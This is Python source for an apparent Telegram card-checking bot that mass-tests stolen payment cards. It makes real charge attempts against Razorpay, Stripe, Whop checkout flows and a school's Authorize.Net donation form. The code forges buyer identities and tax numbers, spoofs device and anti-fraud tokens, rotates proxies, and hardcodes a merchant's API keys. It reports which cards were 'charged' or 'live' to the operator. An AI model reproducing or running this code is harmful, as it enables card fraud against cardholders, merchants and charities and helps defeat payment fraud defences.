<b>│  ⚡ 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 𝙈𝙖𝙨𝙨 ⚡  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>💠 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 :</b> <code>𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮</code>
<b>🔄 𝗦𝘁𝗮𝘁𝘂𝘀  :</b> <b>{status_label}</b>
<b>📊 𝗣𝗿𝗼𝗴𝗿𝗲𝘀𝘀:</b> [{bar}] <code>{pct_num}%</code>
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<blockquote>
<b>✅ 𝗖𝗵𝗲𝗰𝗸𝗲𝗱 :</b> <code>{current_attempt_count}/{total}</code>
<b>💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 :</b> <code>{charged}</code>  |  <b>🔥 𝗟𝗶𝘃𝗲 :</b> <code>{approved}</code>
<b>❌ 𝗗𝗲𝗮𝗱    :</b> <code>{dead}</code>  |  <b>⚠️ 𝗘𝗿𝗿𝗼𝗿:</b> <code>{errors}</code>
<b>⏳ 𝗧𝗶𝗺𝗲    :</b> <code>{current_time}</code>
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>👤 𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗕𝘆 :</b> <b>{first_name}</b>
<b>👑 𝗕𝗼𝘁 𝗕𝘆     :</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""

    buttons = [
        [
            Button.inline(f"🔥 𝗟𝗶𝘃𝗲 ({approved})", f"bucket_approved_{session_key}".encode()),
            Button.inline(f"💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 ({charged})", f"bucket_charged_{session_key}".encode())
        ],
        [
            Button.inline(f"❌ 𝗗𝗲𝗮𝗱 ({dead})", f"bucket_dead_{session_key}".encode()),
            toggle_btn
        ],
        [
            Button.inline("🛑 𝗦𝘁𝗼𝗽", f"stop_{session_key}".encode())
        ]
    ]

    try:
        await bot.edit_message(chat_id, message_id, premium_emoji(text), buttons=buttons, parse_mode="html")
    except Exception:
        pass


async def send_filtered_results(chat_id, results, kind):
    bucket = results.get(kind) or []
    if not bucket:
        return False

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{kind.capitalize()}_{chat_id}_{timestamp}.txt"

    async with aiofiles.open(filename, "w", encoding="utf-8") as f:
        await f.write("=" * 60 + "\n")
        await f.write(f"{kind.upper()} — {len(bucket)} cards\n")
        await f.write("=" * 60 + "\n\n")
        for r in bucket:
            await f.write(
                f"{r.get('card', '')} | {r.get('gateway', '-')} | "
                f"{r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '-')}\n"
            )

    try:
        await bot.send_message(chat_id, premium_emoji(f"📄 <b>{len(bucket)} {kind.upper()} card(s)</b>"), file=filename, parse_mode="html")
        return True
    except Exception:
        return False
    finally:
        try:
            os.remove(filename)
        except Exception:
            pass


async def send_final_results(chat_id, results):
    if not results or not isinstance(results, dict):
        results = {"charged": [], "approved": [], "dead": [], "error_cards": [], "errors": 0, "total": 0, "start_time": time.time()}
    if "start_time" not in results:
        results["start_time"] = time.time()

    error_cards = results.get("error_cards", [])
    error_count = len(error_cards)
    if not results.get("total"):
        results["total"] = len(results.get("charged", [])) + len(results.get("approved", [])) + len(results.get("dead", [])) + error_count

    elapsed = int(time.time() - results["start_time"])
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60

    hits_text = ""
    for r in results.get("charged", [])[:5]:
        hits_text += f"✅ <code>{r['card']}</code>\n"
    for r in results.get("approved", [])[:5]:
        hits_text += f"🔥 <code>{r['card']}</code>\n"
    if not hits_text:
        hits_text = "No hits found"

    summary = f"""<b>╭──────────────────────────╮</b>
<b>│  ⚡💳 𝙈𝘼𝙎𝙎 𝙍𝙀𝙎𝙐𝙇𝙏𝙎 💳⚡  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>💳 𝗧𝗼𝘁𝗮𝗹   :</b> <code>{results.get('total', 0)}</code>
<b>💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 :</b> <code>{len(results.get('charged', []))}</code>  |  <b>🔥 𝗟𝗶𝘃𝗲 :</b> <code>{len(results.get('approved', []))}</code>
<b>❌ 𝗗𝗲𝗮𝗱    :</b> <code>{len(results.get('dead', []))}</code>  |  <b>⚠️ 𝗘𝗿𝗿𝗼𝗿:</b> <code>{error_count}</code>
<b>⏱️ 𝗘𝗹𝗮𝗽𝘀𝗲𝗱 :</b> <code>{hours}h {minutes}m {seconds}s</code>
</blockquote>
<b>🎯 𝐓𝐨𝐩 𝐇𝐢𝐭𝐬</b>
<blockquote>{hits_text}</blockquote>
<b>👑 𝗕𝗼𝘁 𝗕𝘆 :</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"Checker_Result_{chat_id}_{timestamp}.txt"
    async with aiofiles.open(filename, "w", encoding="utf-8") as f:
        await f.write(f"CHARGED ({len(results.get('charged', []))}):\n")
        for r in results.get("charged", []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")
        await f.write(f"\nAPPROVED ({len(results.get('approved', []))}):\n")
        for r in results.get("approved", []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")
        await f.write(f"\nDEAD ({len(results.get('dead', []))}):\n")
        for r in results.get("dead", []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")

    try:
        await bot.send_message(chat_id, premium_emoji(summary), file=filename, parse_mode="html")
    except Exception as e:
        print(f"Send final error: {e}")
    finally:
        try:
            os.remove(filename)
        except Exception:
            pass


# ============================================================
# GATEWAYS
# ============================================================
_RZP_BASE62 = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
_RZP_FNAMES = ["Aarav", "Vivaan", "Aditya", "Vihaan", "Arjun", "Rohan", "Karan", "Rahul", "Vikram", "Sanjay"]
_RZP_LNAMES = ["Sharma", "Patel", "Singh", "Verma", "Gupta", "Reddy", "Kumar", "Joshi", "Mehta", "Nair"]
_RZP_STREETS = ["MG Road", "Park Street", "Linking Road", "Banjara Hills", "Civil Lines", "Connaught Place"]
_RZP_CITIES = [("Mumbai", "400001"), ("Delhi", "110001"), ("Bangalore", "560001"), ("Pune", "411001")]

STRIPE_API_EXTRACT = "https://rylax.pro/bot.js/process"
STRIPE_UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
]
WHOP_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
_STATE_ZIPS = {"NY": "10001", "CA": "90210", "TX": "75001", "FL": "33101", "IL": "60601"}
_STATE_CITY = {"NY": "New York", "CA": "Los Angeles", "TX": "Dallas", "FL": "Miami", "IL": "Chicago"}


def _hitter_proxy_url():
    px_list = load_proxies()
    if not px_list:
        return None
    for _ in range(min(5, len(px_list))):
        raw = random.choice(px_list).strip()
        if not raw or raw.startswith("#"):
            continue
        parsed = parse_proxy_entry(raw)
        if parsed and parsed.get("url"):
            return parsed["url"]
    return None


async def _proxy_aware_get(sess: aiohttp.ClientSession, url: str, px_u: str | None, **kwargs):
    if px_u:
        try:
            resp = await sess.get(url, proxy=px_u, **kwargs)
            if resp.status != 407:
                return resp
            await resp.release()
        except Exception:
            pass
    return await sess.get(url, **kwargs)


async def _proxy_aware_post(sess: aiohttp.ClientSession, url: str, px_u: str | None, **kwargs):
    if px_u:
        try:
            resp = await sess.post(url, proxy=px_u, **kwargs)
            if resp.status != 407:
                return resp
            await resp.release()
        except Exception:
            pass
    return await sess.post(url, **kwargs)


async def _rzp_check_async(site_url: str, proxy_str: str | None, cc: str) -> str:
    parts = cc.split("|")
    cc_num, mm, yy, cvv = parts[0], parts[1].zfill(2), parts[2][-2:], parts[3]
    name = f"{random.choice(_RZP_FNAMES)} {random.choice(_RZP_LNAMES)}"
    phone = "+91" + str(random.choice([6, 7, 8, 9])) + "".join(str(random.randint(0, 9)) for _ in range(9))
    email = name.lower().replace(" ", ".") + str(random.randint(10, 99)) + "@gmail.com"
    city, pin = random.choice(_RZP_CITIES)
    address = f"{random.randint(10, 999)} {random.choice(_RZP_STREETS)}, {city}-{pin}"
    pan = (
        "".join(random.choices(string.ascii_uppercase, k=5))
        + "".join(random.choices(string.digits, k=4))
        + random.choice(string.ascii_uppercase)
    )

    h = hashlib.sha1(secrets.token_bytes(16)).hexdigest()
    ts = str(int(time.time() * 1000))
    rnd = str(random.randrange(10**8)).zfill(8)
    rzp_device_id = f"1.{h}.{ts}.{rnd}"
    rzp_unified_session_id = "".join(secrets.choice(_RZP_BASE62) for _ in range(14))
    page_origin = urlparse(site_url).scheme + "://" + (urlparse(site_url).hostname or "pages.razorpay.com")
    px_u = _normalize_proxy_url(proxy_str) if proxy_str else None
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

    timeout = aiohttp.ClientTimeout(total=25, connect=10)
    jar = aiohttp.CookieJar(unsafe=True)
    async with aiohttp.ClientSession(timeout=timeout, cookie_jar=jar) as session:
        try:
            async with await _proxy_aware_get(session, "https://checkout.razorpay.com/v1/checkout.js", px_u, ssl=False) as js_r:
                js = await js_r.text(errors="ignore")
            m_b = re.search(r'g="([a-f0-9]{40})"', js)
            m_v = re.search(r'build_v1:"([a-f0-9]{40})"', js)
            build = m_b.group(1) if m_b else "afa3662e035e66c495f2ddc21c6f030530870f53"
            build_v1 = m_v.group(1) if m_v else "da4ee3f43a28ad81dba8ed06daf899a4520c691f"
        except Exception:
            build = "afa3662e035e66c495f2ddc21c6f030530870f53"
            build_v1 = "da4ee3f43a28ad81dba8ed06daf899a4520c691f"

        async with await _proxy_aware_get(session, site_url, px_u, headers={"Accept": "text/html,*/*", "User-Agent": ua}, ssl=False) as r:
            page_html = await r.text(errors="ignore")

        m = re.search(r"var data = ({.*?});", page_html, re.DOTALL)
        if not m:
            return "Razorpay page data not found"
        init_data = json.loads(m.group(1))
        if "error_code" in init_data:
            return str(init_data.get("message", "Razorpay page error"))[:160]

        kyid = init_data["key_id"]
        plink = init_data["payment_link"]["id"]
        ppid = init_data["payment_link"]["payment_page_items"][0]["id"]
        klh = init_data.get("keyless_header", "")
        try:
            item_amt = init_data["payment_link"]["payment_page_items"][0].get("item", {}).get("amount")
            amo = int(item_amt) if item_amt else int(init_data["payment_link"].get("min_amount_value", 100))
        except Exception:
            amo = 100
        if amo < 1:
            amo = 100

        h_order = {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": page_origin,
            "Referer": page_origin + "/",
            "User-Agent": ua,
        }
        async with await _proxy_aware_post(
            session,
            f"https://api.razorpay.com/v1/payment_pages/{plink}/order",
            px_u,
            headers=h_order,
            json={"notes": {"comment": "", "name": name}, "line_items": [{"payment_page_item_id": ppid, "amount": amo}]},
            ssl=False,
        ) as resp_o:
            od = await resp_o.json(content_type=None)

        if not isinstance(od, dict) or "error" in od:
            return str((od or {}).get("error", {}).get("description", "Order failed"))[:160]
        order_id = od["order"]["id"]
        checkout_id = order_id.split("_")[1]

        async with await _proxy_aware_get(
            session,
            "https://api.razorpay.com/v1/checkout/public",
            px_u,
            params={
                "traffic_env": "canary",
                "build": build,
                "build_v1": build_v1,
                "checkout_v2": "1",
                "new_session": "1",
                "keyless_header": klh,
                "rzp_device_id": rzp_device_id,
                "unified_session_id": rzp_unified_session_id,
            },
            headers={"Accept": "text/html,*/*", "Referer": page_origin + "/", "User-Agent": ua},
            ssl=False,
        ) as r_pub:
            pub_html = await r_pub.text(errors="ignore")

        m_st = re.search(r'window.session_token="([^"]+)"', pub_html)
        sessid = m_st.group(1) if m_st else ""
        if not sessid:
            return "session_token not found"

        token_b64 = base64.b64encode(
            json.dumps(
                [
                    {"name": "sardine", "metadata": {"session_id": checkout_id}},
                    {
                        "name": "stripe_radar",
                        "metadata": {"session_id": "rse_" + "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(22))},
                    },
                ],
                separators=(",", ":"),
            ).encode()
        ).decode()

        h_create = {
            "Accept": "*/*",
            "Content-type": "application/x-www-form-urlencoded",
            "Origin": "https://api.razorpay.com",
            "Referer": (
                f"https://api.razorpay.com/v1/checkout/public?traffic_env=canary&build={build}"
                f"&build_v1={build_v1}&checkout_v2=1&new_session=1&unified_session_id={rzp_unified_session_id}&session_token={sessid}"
            ),
            "User-Agent": ua,
            "x-session-token": sessid,
        }
        data_create = {
            "user_risk_providers_token": token_b64,
            "notes[comment]": "",
            "notes[email]": email,
            "notes[phone]": phone[3:],
            "notes[full_name_of_the_donor]": name,
            "notes[full_address_of_the_donor]": address,
            "notes[pan_number]": pan,
            "payment_link_id": plink,
            "key_id": kyid,
            "contact": phone,
            "email": email,
            "currency": "INR",
            "_[integration]": "payment_pages",
            "_[checkout_id]": checkout_id,
            "_[device.id]": rzp_device_id,
            "_[library]": "checkoutjs",
            "_[platform]": "browser",
            "_[os]": "windows",
            "_[referer]": site_url,
            "_[shield][fhash]": h,
            "_[shield][tz]": "330",
            "_[device_id]": rzp_device_id,
            "_[build]": build,
            "_[request_index]": "1",
            "amount": amo,
            "order_id": order_id,
            "method": "card",
            "card[number]": cc_num,
            "card[cvv]": cvv,
            "card[name]": name,
            "card[expiry_month]": mm,
            "card[expiry_year]": yy,
            "save": "0",
        }
        async with await _proxy_aware_post(
            session,
            "https://api.razorpay.com/v1/standard_checkout/payments/create/ajax",
            px_u,
            params={"x_entity_id": order_id, "session_token": sessid, "keyless_header": klh},
            headers=h_create,
            data=data_create,
            ssl=False,
        ) as r_final:
            txt = await r_final.text(errors="ignore")

        try:
            j = json.loads(txt)
            if isinstance(j, dict) and "error" in j:
                return str(j["error"].get("description", txt))[:180]
            if isinstance(j, dict) and "payment_id" in j:
                return f"CHARGED / payment_id: {j['payment_id']} | redirect: {str(j.get('redirect')).lower()}"
        except Exception:
            pass
        return txt[:180]


def _stripe_fresh_session():
    b = secrets.token_hex(16)
    return {
        "guid": b[:8] + b[8:16] + "b",
        "muid": b[16:24] + b[24:32] + "b",
        "sid": b[32:40] + b[40:48] + "b",
        "client_session_id": f"{secrets.token_hex(4)}-{secrets.token_hex(2)}-{secrets.token_hex(2)}-{secrets.token_hex(2)}-{secrets.token_hex(6)}",
        "checkout_config_id": f"{secrets.token_hex(4)}-{secrets.token_hex(2)}-{secrets.token_hex(2)}-{secrets.token_hex(2)}-{secrets.token_hex(6)}",
    }


def _stripe_headers():
    return {
        "Sec-Ch-Ua-Platform": '"Windows"',
        "User-Agent": random.choice(STRIPE_UA_POOL),
        "Accept": "application/json",
        "Sec-Ch-Ua": '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://checkout.stripe.com",
        "Referer": "https://checkout.stripe.com/",
    }


async def stripe_extract_from_api(session, url, proxy_url=None):
    try:
        api_url = f"{STRIPE_API_EXTRACT}?url={quote(url, safe='')}&cc=dummy"
        async with await _proxy_aware_get(
            session,
            api_url,
            proxy_url,
            headers={"User-Agent": random.choice(STRIPE_UA_POOL)},
            timeout=aiohttp.ClientTimeout(total=25),
        ) as r:
            if r.status != 200:
                return None, None, None
            d = await r.json(content_type=None)
        if not isinstance(d, dict) or not d.get("success"):
            return None, None, None
        co = d.get("checkout_data") or {}
        return co.get("pk_live"), co.get("cs_live"), (str(co["amount"]) if "amount" in co else None)
    except Exception:
        return None, None, None


async def stripe_manual_extract(session, url, proxy_url=None):
    m = re.search(r"cs_(live|test)_([a-zA-Z0-9_]+)", url)
    if not m:
        return None, None, None
    cs = m.group(0)
    pk = amt = None
    try:
        async with await _proxy_aware_get(
            session,
            url,
            proxy_url,
            headers={"User-Agent": random.choice(STRIPE_UA_POOL)},
            timeout=aiohttp.ClientTimeout(total=15),
        ) as r:
            if r.status != 200:
                return None, cs, None
            content = await r.text()
        for p in [r"(pk_live_[a-zA-Z0-9_]{40,150})", r"(pk_test_[a-zA-Z0-9_]{40,150})"]:
            mm = re.search(p, content)
            if mm:
                pk = mm.group(1)
                break
        for p in [r'"amount":\s*(\d+)', r'"total":\s*(\d+)', r"amount:\s*(\d+)"]:
            mm = re.search(p, content)
            if mm and mm.group(1).isdigit():
                amt = mm.group(1)
                break
    except Exception:
        pass
    return pk, cs, amt


async def stripe_request_1(session, pk, cs, cc, proxy_url=None):
    s = _stripe_fresh_session()
    h = _stripe_headers()
    em = f"user{int(time.time())}{secrets.token_hex(3)}@example.com"
    nm = f"Test Customer {secrets.token_hex(4)}"
    dp = [
        "type=card",
        f'card%5Bnumber%5D={cc["number"]}',
        f'card%5Bcvc%5D={cc["cvc"]}',
        f'card%5Bexp_month%5D={cc["exp_month"]}',
        f'card%5Bexp_year%5D={cc["exp_year"][-2:]}',
        f"billing_details%5Bname%5D={quote(nm)}",
        f"billing_details%5Bemail%5D={quote(em)}",
        "billing_details%5Baddress%5D%5Bcountry%5D=US",
        f'guid={s["guid"]}',
        f'muid={s["muid"]}',
        f'sid={s["sid"]}',
        f"key={pk}",
        f'client_attribution_metadata%5Bclient_session_id%5D={s["client_session_id"]}',
        f"client_attribution_metadata%5Bcheckout_session_id%5D={cs}",
        f'client_attribution_metadata%5Bcheckout_config_id%5D={s["checkout_config_id"]}',
    ]
    try:
        async with await _proxy_aware_post(
            session,
            "https://api.stripe.com/v1/payment_methods",
            proxy_url,
            headers=h,
            data="&".join(dp),
            timeout=aiohttp.ClientTimeout(total=25),
        ) as r:
            rj = await r.json(content_type=None)
        if isinstance(rj, dict) and str(rj.get("id", "")).startswith("pm_"):
            return True, rj, ""
        err = (rj.get("error") or {}).get("message", "No pm") if isinstance(rj, dict) else "Bad"
        return False, rj if isinstance(rj, dict) else {}, err
    except Exception as e:
        return False, {"error": {"message": str(e)}}, str(e)


async def stripe_request_2(session, pk, cs, pm_id, amount, proxy_url=None):
    s = _stripe_fresh_session()
    h = _stripe_headers()
    dp = [
        "eid=NA",
        f"payment_method={pm_id}",
        f"expected_amount={amount}",
        "expected_payment_method_type=card",
        f'guid={s["guid"]}',
        f'muid={s["muid"]}',
        f'sid={s["sid"]}',
        f"key={pk}",
        f'client_attribution_metadata%5Bclient_session_id%5D={s["client_session_id"]}',
        f"client_attribution_metadata%5Bcheckout_session_id%5D={cs}",
        f'client_attribution_metadata%5Bcheckout_config_id%5D={s["checkout_config_id"]}',
    ]
    try:
        async with await _proxy_aware_post(
            session,
            f"https://api.stripe.com/v1/payment_pages/{cs}/confirm",
            proxy_url,
            headers=h,
            data="&".join(dp),
            timeout=aiohttp.ClientTimeout(total=25),
        ) as r:
            rj = await r.json(content_type=None)
        if not isinstance(rj, dict):
            return False, {}, "Bad"
        st = rj.get("status")
        if st in ("succeeded", "requires_action", "processing", "requires_capture"):
            return True, rj, st
        if "error" in rj:
            return False, rj, rj["error"].get("message", "Error")
        return False, rj, f"Unknown: {st}"
    except Exception as e:
        return False, {"error": {"message": str(e)}}, str(e)


async def stripe_check_card(session, card, pk, cs, amount, proxy_url=None):
    p = card.split("|")
    if len(p) < 4:
        return {"status": "Declined", "message": "Invalid card", "card": card}
    cc = {
        "number": p[0],
        "exp_month": p[1].zfill(2),
        "exp_year": "20" + p[2] if len(p[2]) == 2 else p[2],
        "cvc": p[3],
    }
    ok1, r1, m1 = await stripe_request_1(session, pk, cs, cc, proxy_url)
    if not ok1:
        return {"status": "Declined", "message": f"PM: {m1}", "card": card}
    pm = r1.get("id")
    ok2, r2, m2 = await stripe_request_2(session, pk, cs, pm, amount, proxy_url)
    if ok2:
        st = r2.get("status", "")
        if st == "succeeded":
            return {"status": "Charged", "message": "Charged", "card": card, "amount": amount}
        if st == "requires_action":
            return {"status": "Approved", "message": "3DS required", "card": card, "amount": amount}
        if st == "processing":
            return {"status": "Charged", "message": "Processing", "card": card, "amount": amount}
        return {"status": "Approved", "message": st, "card": card, "amount": amount}
    return {"status": "Declined", "message": m2, "card": card}


def _whop_extract(html_text, url=""):
    plan_id = account_id = None
    if url:
        for part in urlparse(url).path.strip("/").split("/"):
            if part.startswith("plan_"):
                plan_id = part
                break
    if not plan_id:
        pm = re.search(r'"(plan_[a-zA-Z0-9]+)"', html_text)
        if pm:
            plan_id = pm.group(1)
    am = re.search(r'"(biz_[a-zA-Z0-9]+)"', html_text)
    if am:
        account_id = am.group(1)
    return plan_id, account_id


async def process_whop_checkout(url, cc, proxy_url=None):
    if _curl_requests is None:
        return {"success": False, "message": "curl_cffi not installed", "amount": 0, "currency": "USD"}
    session = _curl_requests.Session(impersonate="chrome120")
    proxies = {"http": proxy_url, "https": proxy_url} if proxy_url else None
    aff = parse_qs(urlparse(url).query).get("a", [""])[0]
    amount, currency = 0.0, "USD"
    try:
        r1 = await asyncio.to_thread(
            lambda: session.get(url, headers={"accept": "text/html,*/*", "user-agent": WHOP_UA}, proxies=proxies, verify=False, timeout=15)
        )
        html_text = r1.text if r1 else ""
        plan_id, account_id = _whop_extract(html_text, url)
        if not plan_id:
            return {"success": False, "message": "Plan ID not found", "amount": 0, "currency": "USD"}
        pk_m = re.search(r"pk_(?:live|test)_[a-zA-Z0-9]{20,}", html_text.replace("\\", ""))
        stripe_key = pk_m.group(0) if pk_m else ""
        if not stripe_key:
            return {"success": False, "message": "Stripe key not found", "amount": 0, "currency": "USD"}
        tok_payload = {
            "card[number]": cc["number"],
            "card[exp_month]": cc["month"],
            "card[exp_year]": cc["year"],
            "card[cvc]": cc["cvv"],
            "card[name]": cc["name"],
            "card[address_line1]": cc["line1"],
            "card[address_city]": cc["city"],
            "card[address_state]": cc["state"],
            "card[address_zip]": cc["postal"],
            "card[address_country]": "US",
        }
        rs = await asyncio.to_thread(
            lambda: session.post(
                "https://api.stripe.com/v1/tokens",
                data=tok_payload,
                headers={"Authorization": f"Bearer {stripe_key}", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://whop.com"},
                proxies=proxies,
                verify=False,
                timeout=15,
            )
        )
        stok = rs.json().get("id") if rs and rs.status_code < 400 else None
        if not stok:
            return {"success": False, "message": "Stripe token failed", "amount": 0, "currency": "USD"}
        hh = {
            "accept": "application/json",
            "content-type": "application/json",
            "user-agent": WHOP_UA,
            "x-trace-id": secrets.token_hex(16),
            "referer": url,
            "origin": "https://whop.com",
        }
        p2 = {
            "items": [{"plan": plan_id, "quantity": 1}],
            "buyer": {"email": cc["email"], "name": cc["name"]},
            "billing_details": {"email": cc["email"], "name": cc["name"]},
        }
        if aff:
            p2["affiliate_code"] = aff
        r2 = await asyncio.to_thread(
            lambda: session.post("https://whop.com/api/v1/checkout_sessions", json=p2, headers=hh, proxies=proxies, verify=False, timeout=15)
        )
        if not r2 or r2.status_code >= 400:
            return {"success": False, "message": "Checkout session failed", "amount": 0, "currency": "USD"}
        d2 = r2.json()
        chs, csec = d2.get("id", ""), d2.get("client_secret", "")
        acc = d2.get("seller", {}).get("id") or account_id or ""
        q = d2.get("quote", {})
        amount = float(q.get("base_amount", 0) or 0)
        currency = str(q.get("base_currency", "USD")).upper()
        if not chs or not csec:
            return {"success": False, "message": "No checkout ID", "amount": amount, "currency": currency}
        session.cookies.set(f"whop_checkout_key_{chs}", csec, domain="whop.com")
        addr = {"country": "US", "line1": cc["line1"], "city": cc["city"], "state": cc["state"], "postal_code": cc["postal"]}
        hh["x-trace-id"] = secrets.token_hex(16)
        rt = await asyncio.to_thread(
            lambda: session.post(
                "https://whop.com/api/v1/confirmation_tokens",
                json={
                    "account_id": acc,
                    "type": "card",
                    "payment_method": {
                        "type": "card",
                        "category": "card",
                        "email": cc["email"],
                        "card": {"token": stok},
                        "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr},
                    },
                    "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr},
                    "checkout_session_id": chs,
                },
                headers=hh,
                proxies=proxies,
                verify=False,
                timeout=15,
            )
        )
        ctok = (rt.json().get("id") or rt.json().get("confirmation_token")) if rt and rt.status_code < 400 else None
        if not ctok:
            return {"success": False, "message": "Confirmation token failed", "amount": amount, "currency": currency}
        hh["x-trace-id"] = secrets.token_hex(16)
        rp = await asyncio.to_thread(
            lambda: session.post(
                f"https://whop.com/api/v1/checkout_sessions/{chs}/confirm",
                json={"confirmation_token": ctok, "account_id": acc, "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr}},
                headers=hh,
                proxies=proxies,
                verify=False,
                timeout=15,
            )
        )
        pr = rp.json() if rp else {}
        st = pr.get("status") or pr.get("payment_status", "")
        msg = (pr.get("error") or {}).get("message") or pr.get("message") or pr.get("decline_reason") or "Declined"
        if rp and rp.status_code < 400 and st in ("succeeded", "paid", "complete"):
            return {"success": True, "message": "Payment successful", "amount": amount, "currency": currency}
        return {"success": False, "message": msg, "amount": amount, "currency": currency}
    except Exception as e:
        return {"success": False, "message": str(e)[:100], "amount": amount, "currency": currency}


async def check_paypal_charge_card(cc_data: str, proxy_str: str | None = None) -> dict:
    return {
        "status": "Site Error",
        "message": "UPCOMING GATEWAY (PayPal token flow under upgrade)",
        "card": cc_data,
        "gateway": "PAYPAL $1.00 [UPCOMING]",
        "price": "1.00 USD",
    }


_AU_CLIENT_KEY = "88uBHDjfPcY77s4jP6JC5cNjDH94th85m2sZsq83gh4pjBVWTYmc4WUdCW7EbY6F"
_AU_LOGIN_ID = "93HEsxKeZ4D"
_AU_BASE_URL = "https://www.jetsschool.org"
_AU_FORM_ID = "6913"
_AU_API_URL = "https://api2.authorize.net/xml/v1/request.api"


async def check_authorizenet_card(cc_full: str, proxy_str: str | None = None) -> dict:
    return {
        "status": "Site Error",
        "message": "UPCOMING GATEWAY (Authorize.Net form selector update pending)",
        "card": cc_full,
        "gateway": "AUTHORIZE.NET $1.00 [UPCOMING]",
        "price": "1.00 USD",
    }


async def _legacy_check_authorizenet_card(cc_full: str, proxy_str: str | None = None) -> dict:
    parts = cc_full.strip().split("|")
    if len(parts) < 4:
        return {"status": "Dead", "message": "Invalid CC format", "card": cc_full, "gateway": "AUTHORIZE.NET $1.00", "price": "1.00 USD"}
    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip().zfill(2), parts[2].strip(), parts[3].strip()
    expire_token = f"{mm}{yy[-2:]}"
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
    px_u = _normalize_proxy_url(proxy_str) if proxy_str else None
    timeout = aiohttp.ClientTimeout(total=28, connect=10)
    jar = aiohttp.CookieJar(unsafe=True)

    try:
        async with aiohttp.ClientSession(timeout=timeout, cookie_jar=jar) as sess:
            async with await _proxy_aware_get(sess, f"{_AU_BASE_URL}/donate/?form-id={_AU_FORM_ID}", px_u, headers={"User-Agent": ua}, ssl=False) as r_init:
                page_html = await r_init.text(errors="ignore")

            hash_m = re.search(r'name="give-form-hash" value="(.*?)"', page_html)
            if not hash_m:
                return {"status": "Dead", "message": "Could not extract give-form-hash", "card": cc_full, "gateway": "AUTHORIZE.NET $1.00", "price": "1.00 USD"}
            form_hash = hash_m.group(1)

            payload = {
                "securePaymentContainerRequest": {
                    "merchantAuthentication": {"name": _AU_LOGIN_ID, "clientKey": _AU_CLIENT_KEY},
                    "data": {
                        "type": "TOKEN",
                        "id": str(int(time.time() * 1000)),
                        "token": {"cardNumber": cc, "expirationDate": expire_token, "cardCode": cvv},
                    },
                }
            }
            async with await _proxy_aware_post(
                sess,
                _AU_API_URL,
                px_u,
                json=payload,
                headers={"Content-Type": "application/json", "Origin": _AU_BASE_URL, "Referer": f"{_AU_BASE_URL}/", "User-Agent": ua},
                ssl=False,
            ) as r_tok:
                raw_tok = await r_tok.read()
            tok_data = json.loads(raw_tok.decode("utf-8-sig"))
            if tok_data.get("messages", {}).get("resultCode") != "Ok":
                err_msg = tok_data.get("messages", {}).get("message", [{}])[0].get("text", "Tokenization Failed")
                return {"status": "Dead", "message": err_msg[:150], "card": cc_full, "gateway": "AUTHORIZE.NET $1.00", "price": "1.00 USD"}

            descriptor = tok_data["opaqueData"]["dataDescriptor"]
            value = tok_data["opaqueData"]["dataValue"]

            fname = random.choice(["John", "Michael", "David", "Daniel", "Chris"])
            lname = random.choice(["Smith", "Johnson", "Brown", "Davis", "Wilson"])
            email = f"{fname.lower()}.{lname.lower()}{random.randint(100,999)}@gmail.com"
            post_data = {
                "give-form-id": _AU_FORM_ID,
                "give-form-title": "Donate",
                "give-current-url": f"{_AU_BASE_URL}/donate/?form-id={_AU_FORM_ID}",
                "give-form-url": f"{_AU_BASE_URL}/donate/",
                "give-form-minimum": "1.00",
                "give-form-maximum": "999999.99",
                "give-amount": "1.00",
                "payment-mode": "authorize",
